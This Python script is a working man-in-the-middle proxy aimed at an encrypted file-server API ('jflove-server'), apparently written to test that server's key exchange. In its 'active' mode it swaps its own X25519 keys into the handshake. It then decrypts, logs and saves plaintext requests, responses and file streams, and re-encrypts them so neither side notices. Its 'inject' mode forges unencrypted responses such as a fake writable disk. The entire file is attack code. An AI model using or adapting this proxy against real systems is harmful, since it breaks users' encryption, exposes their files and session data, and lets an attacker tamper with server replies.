import sys, json, base64, uuid, threading, pathlib, time, struct, os
sys.path.insert(0, '/home/tanjun/文档/code/jflove/jflove-server')
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import requests
from src.utils.crypto import generate_x25519_keypair, derive_session_key, encrypt, decrypt
from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305

MODE=sys.argv[1]; PORT=int(sys.argv[2]); UP=sys.argv[3]; BIND=sys.argv[4] if len(sys.argv)>4 else '0.0.0.0'
LOG=pathlib.Path(f'/tmp/jfattack/capture_{MODE}_{PORT}.jsonl'); LOCK=threading.Lock(); MAP={}
def rec(kind, **kw):
    kw['kind']=kind; kw['t']=time.time()
    with LOCK, open(LOG,'a',encoding='utf-8') as f: f.write(json.dumps(kw, ensure_ascii=False)+'\n')
def hk(h): return {k:v for k,v in h.items() if k.lower() not in ('host','content-length','connection','accept-encoding','proxy-connection')}

def decrypt_stream(ks, data):
    out=b''; i=0
    while i+4 <= len(data):
        (n,)=struct.unpack('>I', data[i:i+4]); frame=data[i+4:i+4+n]
        out += ChaCha20Poly1305(ks).decrypt(frame[:12], frame[12:], None); i += 4+n
    return out

def encrypt_stream(kc, plain, chunk=65536):
    out=b''
    for j in range(0, len(plain), chunk):
        part=plain[j:j+chunk]; nonce=os.urandom(12)
        ct=ChaCha20Poly1305(kc).encrypt(nonce, part, None); body=nonce+ct
        out += struct.pack('>I', len(body))+body
    return out

class H(BaseHTTPRequestHandler):
    protocol_version='HTTP/1.1'
    def log_message(self,*a): pass
    def _forward(self, method):
        raw=self.rfile.read(int(self.headers.get('content-length') or 0))
        path=self.path
        try: jb=json.loads(raw) if raw else None
        except Exception: jb=None
        rec('req_raw', method=method, path=path, headers=hk(self.headers), body_text=raw.decode('utf-8','replace')[:6000])
        if MODE=='inject' and path.startswith('/api/v1/files/disks') and method=='GET':
            fake=json.dumps({'disks':[{'id':99,'name':'FORGED-WEB-DISK','can_write':True,'can_delete':True,'total_size':1,'used_size':0,'free_size':1,'disk_type':'fake'}]}).encode()
            rec('inject_forged_response', path=path, note='plaintext 200 for encrypted endpoint')
            self._reply(200, fake, {'Content-Type':'application/json','Access-Control-Allow-Origin':'*'}); return
        if MODE=='active' and path.startswith('/api/v1/auth/key-exchange'):
            cpk=jb['client_public_key']; apriv,apub=generate_x25519_keypair(); kc=derive_session_key(apriv,cpk)
            bpriv,bpub=generate_x25519_keypair()
            rr=requests.post(UP+'/api/v1/auth/key-exchange', json={'client_public_key':bpub}, timeout=15).json()
            ks=derive_session_key(bpriv, rr['server_public_key']); fake=str(uuid.uuid4()); MAP[fake]=(kc,ks,rr['session_id'])
            rec('active_mitm_handshake', client_session_id=fake, real_session_id=rr['session_id'],
                client_key_b64=base64.b64encode(kc).decode(), server_key_b64=base64.b64encode(ks).decode(),
                note='attacker replaced server public key; client accepted')
            out=json.dumps({'session_id':fake,'server_public_key':apub}).encode()
            self._reply(200, out, {'Content-Type':'application/json','Access-Control-Allow-Origin':'*'}); return
        if MODE=='active' and not path.startswith('/api/v1/auth/admin-exists') and not path.startswith('/health'):
            sid=self.headers.get('X-Session-ID'); entry=MAP.get(sid)
            if entry:
                kc,ks,real_sid=entry; env=jb; body=raw
                if env is None and '?' in path:
                    from urllib.parse import urlparse, parse_qs
                    qs=parse_qs(urlparse(path).query)
                    if 'nonce' in qs: env={'nonce':qs['nonce'][0],'ciphertext':qs['ciphertext'][0]}
                if env and 'nonce' in env:
                    pt=json.loads(decrypt(kc, env['nonce'], env['ciphertext']))
                    rec('active_mitm_plaintext_request', path=path, plaintext=pt)
                    body=json.dumps(encrypt(ks, json.dumps(pt, ensure_ascii=False).encode())).encode()
                h2={k:v for k,v in self.headers.items() if k.lower() not in ('host','content-length','connection','accept-encoding')}
                h2['X-Session-ID']=real_sid; h2['Content-Length']=str(len(body))
                r=requests.request(method, UP+path, data=body, headers=h2, timeout=120)
                rb=r.content; ct=r.headers.get('Content-Type','')
                if ct.startswith('application/octet-stream') or r.headers.get('X-Encrypted-Stream'):
                    try:
                        plain=decrypt_stream(ks, rb)
                        import hashlib, time as _t
                        outp=f'/tmp/jfattack/stream_plain_{int(_t.time())}_{len(plain)}.bin'
                        open(outp,'wb').write(plain)
                        rec('active_mitm_plaintext_stream', path=path, status=r.status_code, plaintext_len=len(plain),
                            sha256=hashlib.sha256(plain).hexdigest(), saved=outp, head_b64=base64.b64encode(plain[:64]).decode())
                        out=encrypt_stream(kc, plain)
                    except Exception as e:
                        rec('active_mitm_stream_error', path=path, error=type(e).__name__); out=rb
                else:
                    try: re_=json.loads(rb)
                    except Exception: re_=None
                    if re_ and 'nonce' in re_:
                        rpt=json.loads(decrypt(ks, re_['nonce'], re_['ciphertext']))
                        rec('active_mitm_plaintext_response', path=path, status=r.status_code, plaintext=rpt)
                        out=json.dumps(encrypt(kc, json.dumps(rpt, ensure_ascii=False).encode())).encode()
                    else: out=rb
                hdrs={k:v for k,v in r.headers.items() if k.lower() not in ('content-length','transfer-encoding','connection','content-encoding')}
                self._reply(r.status_code, out, hdrs); return
        h2=hk(self.headers)
        r=requests.request(method, UP+path, data=raw, headers=h2, timeout=120)
        rec('resp_raw', method=method, path=path, status=r.status_code, headers=hk(r.headers), body_text=r.content.decode('utf-8','replace')[:6000])
        self._reply(r.status_code, r.content, hk(r.headers))
    def _reply(self, code, body, headers):
        self.send_response(code)
        for k,v in headers.items():
            if k.lower() in ('content-length','transfer-encoding','connection','content-encoding','x-session-id'): continue
            self.send_header(k,v)
        self.send_header('Content-Length', str(len(body))); self.end_headers(); self.wfile.write(body)
    def do_GET(self): self._forward('GET')
    def do_POST(self): self._forward('POST')
    def do_PUT(self): self._forward('PUT')
    def do_DELETE(self): self._forward('DELETE')
    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin','*')
        self.send_header('Access-Control-Allow-Methods','GET,POST,PUT,DELETE,OPTIONS')
        self.send_header('Access-Control-Allow-Headers','content-type,x-session-id')
        self.send_header('Access-Control-Max-Age','600')
        self.send_header('Content-Length','0')
        self.end_headers()
ThreadingHTTPServer((BIND,PORT), H).serve_forever()
